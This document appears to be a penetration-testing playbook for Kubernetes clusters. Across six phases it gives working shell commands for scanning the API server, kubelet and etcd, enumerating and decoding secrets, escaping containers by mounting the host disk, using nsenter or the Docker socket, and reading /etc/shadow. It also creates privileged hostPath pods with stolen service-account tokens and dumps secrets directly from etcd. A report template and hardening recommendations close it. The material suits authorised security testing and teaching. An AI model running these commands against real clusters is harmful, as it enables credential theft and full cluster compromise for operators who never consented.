# Kubernetes Cluster Security Testing — API Server to Node Escape

## Overview
Comprehensive playbook for Kubernetes cluster penetration testing. Covers API server discovery
and unauthenticated access testing, pod/secret/configmap enumeration, container escape to node,
service account token abuse for privilege escalation, and direct etcd access for full cluster
compromise. Kubernetes misconfigurations are endemic — default service accounts, excessive RBAC
grants, and missing network policies create attack paths from a single pod to complete cluster
takeover.

## Prerequisites
```bash
apt-get update && apt-get install -y curl jq
# Install kubectl
curl -LO "https://dl.k8s.io/release/$(curl -L -s https://dl.k8s.io/release/stable.txt)/bin/linux/amd64/kubectl"
chmod +x kubectl && mv kubectl /usr/local/bin/
pip install kubernetes
mkdir -p /workspace/output
export TARGET_API="https://10.10.10.100:6443"
export K8S_TOKEN=""
```

---

## Phase 1: API Server Detection & Fingerprinting

```bash
# Scan for Kubernetes API server ports
nmap -sV -p 443,6443,8443,8080,10250,10255,2379,2380 $TARGET_API \
  -oN /workspace/output/k8s_nmap.txt

# Check for unauthenticated API access
curl -sk "${TARGET_API}/api" 2>/dev/null | python3 -m json.tool \
  | tee /workspace/output/k8s_api.txt

# API version info
curl -sk "${TARGET_API}/version" 2>/dev/null | python3 -m json.tool \
  | tee /workspace/output/k8s_version.txt

# Check common unauthenticated endpoints
ENDPOINTS=(
  "/api" "/api/v1" "/apis" "/version"
  "/healthz" "/livez" "/readyz"
  "/api/v1/namespaces" "/api/v1/pods"
  "/api/v1/secrets" "/api/v1/nodes"
  "/openapi/v2" "/swagger.json"
  "/apis/apps/v1" "/metrics"
)

for ep in "${ENDPOINTS[@]}"; do
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "${TARGET_API}${ep}" 2>/dev/null)
  echo "$STATUS: $ep"
done | tee /workspace/output/k8s_endpoint_scan.txt

# Check for insecure API (port 8080 — no auth)
curl -s "http://$(echo $TARGET_API | grep -oE '[0-9.]+'):8080/api" 2>/dev/null

# Kubelet API (port 10250 — authenticated)
curl -sk "https://$(echo $TARGET_API | grep -oE '[0-9.]+'):10250/pods" 2>/dev/null \
  | python3 -m json.tool | head -50 | tee /workspace/output/k8s_kubelet_pods.txt

# Kubelet read-only API (port 10255 — no auth, often disabled)
curl -s "http://$(echo $TARGET_API | grep -oE '[0-9.]+'):10255/pods" 2>/dev/null \
  | python3 -m json.tool | head -50

# Check for Kubernetes Dashboard
curl -sk "https://$(echo $TARGET_API | grep -oE '[0-9.]+'):8443/" 2>/dev/null | head -20
curl -sk "${TARGET_API}/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/" \
  2>/dev/null | head -20
```

---

## Phase 2: Unauthenticated & Anonymous Access Testing

```bash
# Test anonymous access (system:anonymous)
curl -sk "${TARGET_API}/api/v1/namespaces" 2>/dev/null | python3 -m json.tool | head -30 \
  | tee /workspace/output/k8s_anon_namespaces.txt

# Check RBAC for anonymous user
curl -sk "${TARGET_API}/apis/rbac.authorization.k8s.io/v1/clusterrolebindings" 2>/dev/null \
  | jq '.items[] | select(.subjects[]?.name == "system:anonymous" or .subjects[]?.name == "system:unauthenticated") | {name: .metadata.name, role: .roleRef.name}' \
  | tee /workspace/output/k8s_anon_rbac.txt

# Test with kubectl anonymous
kubectl --server="${TARGET_API}" --insecure-skip-tls-verify \
  --token="" auth can-i --list 2>/dev/null \
  | tee /workspace/output/k8s_anon_permissions.txt

# Test with default service account token
kubectl --server="${TARGET_API}" --insecure-skip-tls-verify \
  get pods --all-namespaces 2>/dev/null

# Check for node authorization bypass
curl -sk "${TARGET_API}/api/v1/nodes" 2>/dev/null \
  | jq '.items[].metadata.name' | tee /workspace/output/k8s_nodes.txt

# Test self-subject access review
curl -sk "${TARGET_API}/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectAccessReview","spec":{"resourceAttributes":{"namespace":"default","verb":"list","resource":"secrets"}}}' \
  2>/dev/null | python3 -m json.tool

# Try certificate-based auth (if you have kubelet certs)
curl -sk --cert /var/lib/kubelet/pki/kubelet-client-current.pem \
  "${TARGET_API}/api/v1/pods" 2>/dev/null | head -20
```

---

## Phase 3: Pod, Secret & ConfigMap Enumeration

```bash
# Use token for authenticated requests
AUTH_HEADER="Authorization: Bearer ${K8S_TOKEN}"

# List all namespaces
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/namespaces" \
  | jq -r '.items[].metadata.name' | tee /workspace/output/k8s_namespaces.txt

# List all pods across namespaces
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/pods" \
  | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name) [\(.spec.containers[].image)]"' \
  | tee /workspace/output/k8s_all_pods.txt

# CRITICAL: List all secrets
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/secrets" \
  | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name) [type: \(.type)]"' \
  | tee /workspace/output/k8s_all_secrets.txt

# Decode secret values
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/secrets" \
  | jq -r '.items[] | select(.type != "kubernetes.io/service-account-token") | "=== \(.metadata.namespace)/\(.metadata.name) ===\n" + (.data // {} | to_entries[] | "\(.key): \(.value | @base64d)")' \
  | tee /workspace/output/k8s_secret_values.txt

# List configmaps (often contain credentials/config)
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/configmaps" \
  | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name)"' \
  | tee /workspace/output/k8s_configmaps.txt

# Search configmaps for sensitive data
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/configmaps" \
  | jq -r '.items[] | select(.data != null) | .data | to_entries[] | select(.value | test("password|secret|key|token|credential"; "i")) | "\(.key): \(.value)"' \
  | tee /workspace/output/k8s_configmap_secrets.txt

# List deployments
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/apis/apps/v1/deployments" \
  | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name)"' \
  | tee /workspace/output/k8s_deployments.txt

# List services (discover internal endpoints)
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/services" \
  | jq -r '.items[] | "\(.metadata.namespace)/\(.metadata.name) -> \(.spec.clusterIP):\(.spec.ports[].port)"' \
  | tee /workspace/output/k8s_services.txt

# Check for privileged pods
curl -sk -H "$AUTH_HEADER" "${TARGET_API}/api/v1/pods" \
  | jq -r '.items[] | select(.spec.containers[].securityContext.privileged == true) | "\(.metadata.namespace)/\(.metadata.name) [PRIVILEGED]"' \
  | tee /workspace/output/k8s_privileged_pods.txt
```

---

## Phase 4: Container Escape to Node

```bash
# Check if running in a pod (from inside a compromised container)
ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null

# Check if running as privileged
cat /proc/self/status | grep -i "capeff\|seccomp"
# CapEff: 000001ffffffffff means all capabilities (privileged)

# Method 1: Privileged container — mount host filesystem
if [ -c /dev/sda1 ] || [ -d /host ]; then
  mkdir -p /host-root
  mount /dev/sda1 /host-root 2>/dev/null || mount /dev/vda1 /host-root 2>/dev/null
  ls /host-root/etc/shadow 2>/dev/null && echo "HOST FILESYSTEM MOUNTED"
  # Read sensitive host files
  cat /host-root/etc/shadow 2>/dev/null | tee /workspace/output/k8s_host_shadow.txt
  cat /host-root/root/.ssh/authorized_keys 2>/dev/null
fi

# Method 2: nsenter to host namespace
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash -c "id; hostname" 2>/dev/null \
  | tee /workspace/output/k8s_nsenter.txt

# Method 3: Docker socket escape
if [ -S /var/run/docker.sock ]; then
  echo "DOCKER SOCKET FOUND"
  curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json \
    | python3 -m json.tool | head -30
  # Create breakout container
  curl -s --unix-socket /var/run/docker.sock \
    -X POST http://localhost/containers/create \
    -H "Content-Type: application/json" \
    -d '{"Image":"alpine","Cmd":["cat","/host/etc/shadow"],"Binds":["/:/host"],"Privileged":true}'
fi

# Method 4: Escape via /proc/1/root (host PID namespace)
if [ -d /proc/1/root/etc ]; then
  ls /proc/1/root/etc/shadow 2>/dev/null && echo "HOST PID NAMESPACE SHARED"
fi

# Method 5: cgroup escape (CVE-2022-0492)
if [ -w /sys/fs/cgroup/ ]; then
  echo "Writable cgroup — potential escape vector"
fi

# Check for hostPath mounts (pre-configured escape)
mount | grep -E "type (ext4|xfs|nfs)" | tee /workspace/output/k8s_host_mounts.txt
```

---

## Phase 5: Service Account Token Abuse

```bash
# Extract default service account token (from inside pod)
SA_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
SA_NAMESPACE=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)
API_SERVER="https://kubernetes.default.svc"

echo "Namespace: $SA_NAMESPACE"
echo "Token: ${SA_TOKEN:0:30}..."

# Check SA permissions
curl -sk -H "Authorization: Bearer $SA_TOKEN" \
  "${API_SERVER}/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -X POST -H "Content-Type: application/json" \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"${SA_NAMESPACE}\"}}" \
  | jq '.status.resourceRules[] | select(.verbs | index("*") or index("create") or index("get"))' \
  | tee /workspace/output/k8s_sa_permissions.txt

# List other service account tokens
curl -sk -H "Authorization: Bearer $SA_TOKEN" \
  "${API_SERVER}/api/v1/namespaces/${SA_NAMESPACE}/secrets" \
  | jq -r '.items[] | select(.type == "kubernetes.io/service-account-token") | "\(.metadata.name): \(.data.token | @base64d | .[0:50])..."' \
  | tee /workspace/output/k8s_other_sa_tokens.txt

# Create privileged pod (if create pod permission exists)
curl -sk -H "Authorization: Bearer $SA_TOKEN" \
  -H "Content-Type: application/json" \
  "${API_SERVER}/api/v1/namespaces/${SA_NAMESPACE}/pods" \
  -d '{
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {"name": "pentest-escape"},
    "spec": {
      "containers": [{
        "name": "escape",
        "image": "alpine",
        "command": ["sleep", "3600"],
        "securityContext": {"privileged": true},
        "volumeMounts": [{"name": "host", "mountPath": "/host"}]
      }],
      "volumes": [{"name": "host", "hostPath": {"path": "/", "type": "Directory"}}]
    }
  }' 2>&1 | tee /workspace/output/k8s_create_pod.txt

# Exec into the created pod
kubectl --server="${API_SERVER}" --insecure-skip-tls-verify \
  --token="$SA_TOKEN" exec -it pentest-escape -- cat /host/etc/shadow

# Check for ClusterRole bindings on this SA
curl -sk -H "Authorization: Bearer $SA_TOKEN" \
  "${API_SERVER}/apis/rbac.authorization.k8s.io/v1/clusterrolebindings" \
  | jq -r '.items[] | select(.subjects[]? | .name == "default" and .namespace == "'$SA_NAMESPACE'") | .roleRef.name'
```

---

## Phase 6: etcd Direct Access

```bash
# etcd is the brain of Kubernetes — contains ALL cluster data including secrets

# Check for exposed etcd ports
nmap -sV -p 2379,2380 $(echo $TARGET_API | grep -oE '[0-9.]+') \
  -oN /workspace/output/k8s_etcd_nmap.txt

# Test unauthenticated etcd access
ETCD_HOST=$(echo $TARGET_API | grep -oE '[0-9.]+')
curl -s "http://${ETCD_HOST}:2379/version" \
  | tee /workspace/output/k8s_etcd_version.txt

# List all keys in etcd (unauthenticated)
curl -s "http://${ETCD_HOST}:2379/v3/kv/range" \
  -X POST -d '{"key":"AA==","range_end":"//8=","limit":100}' \
  | python3 -m json.tool | head -50

# Using etcdctl (if available)
export ETCDCTL_API=3
etcdctl --endpoints=http://${ETCD_HOST}:2379 get / --prefix --keys-only \
  | head -50 | tee /workspace/output/k8s_etcd_keys.txt

# Extract secrets from etcd
etcdctl --endpoints=http://${ETCD_HOST}:2379 \
  get /registry/secrets --prefix --keys-only \
  | tee /workspace/output/k8s_etcd_secret_keys.txt

# Read specific secret
etcdctl --endpoints=http://${ETCD_HOST}:2379 \
  get /registry/secrets/default/my-secret \
  | tee /workspace/output/k8s_etcd_secret_data.txt

# Extract all secrets from etcd
etcdctl --endpoints=http://${ETCD_HOST}:2379 \
  get /registry/secrets --prefix \
  | strings | grep -E "password|token|key|secret" \
  | tee /workspace/output/k8s_etcd_secret_strings.txt

# TLS-authenticated etcd access (if you have node certs)
etcdctl --endpoints=https://${ETCD_HOST}:2379 \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  get / --prefix --keys-only 2>/dev/null | head -30

# Extract service account tokens from etcd
etcdctl --endpoints=http://${ETCD_HOST}:2379 \
  get /registry/secrets --prefix 2>/dev/null \
  | strings | grep -A1 "token:" \
  | tee /workspace/output/k8s_etcd_sa_tokens.txt
```

---

## Report Template

```
# Kubernetes Cluster Security Assessment — [CLUSTER]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of Kubernetes cluster security posture]

## Findings

### 1. API Server
- Version: [version]
- Anonymous access: [YES/NO]
- Insecure port (8080): [EXPOSED/DISABLED]
- Dashboard exposed: [YES/NO]

### 2. RBAC Configuration
- Anonymous permissions: [list]
- Overly permissive SAs: [count]
- ClusterAdmin bindings: [count]

### 3. Secrets Exposure
- Secrets readable: [count]
- Credentials found: [database/API keys/tokens]
- ConfigMap secrets: [count]

### 4. Container Security
- Privileged pods: [count]
- Host mounts: [count]
- Docker socket exposed: [YES/NO]
- Node escape achieved: [YES/NO]

### 5. etcd Access
- Unauthenticated access: [YES/NO]
- Data extractable: [YES/NO]
- Encryption at rest: [YES/NO]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Disable anonymous API access and insecure port
2. Apply least-privilege RBAC with namespace isolation
3. Enable PodSecurityStandards (Restricted policy)
4. Encrypt secrets at rest in etcd
5. Require mutual TLS for etcd connections
6. Disable automounting of SA tokens in pods
7. Implement network policies for pod-to-pod traffic
8. Deploy admission controllers (OPA/Kyverno) for policy enforcement
```

---

## Pro Tips

1. **Default service account** in every namespace gets a token auto-mounted — always check `/var/run/secrets/`
2. **etcd without TLS** means full cluster compromise — all secrets, configs, and credentials in plaintext
3. **Kubelet port 10255** (read-only) exposes pod specs including env vars with secrets
4. **Docker socket mount** is the easiest container escape — one API call creates a privileged breakout container
5. **ClusterRoleBinding to default SA** is the most common RBAC mistake — gives namespace SA cluster-wide access
6. **Cloud metadata from pods** — GKE/EKS/AKS pods can reach cloud metadata endpoints for credential theft

## Summary

Kubernetes attack flow: scan for API server/kubelet/etcd ports → test anonymous API access → check RBAC for system:anonymous → enumerate pods/secrets/configmaps with valid token → decode secrets for credentials → check for privileged pods and host mounts → attempt container escape (privileged/docker socket/nsenter) → abuse service account token for privilege escalation → create privileged pod for node access → test direct etcd access for full data extraction.
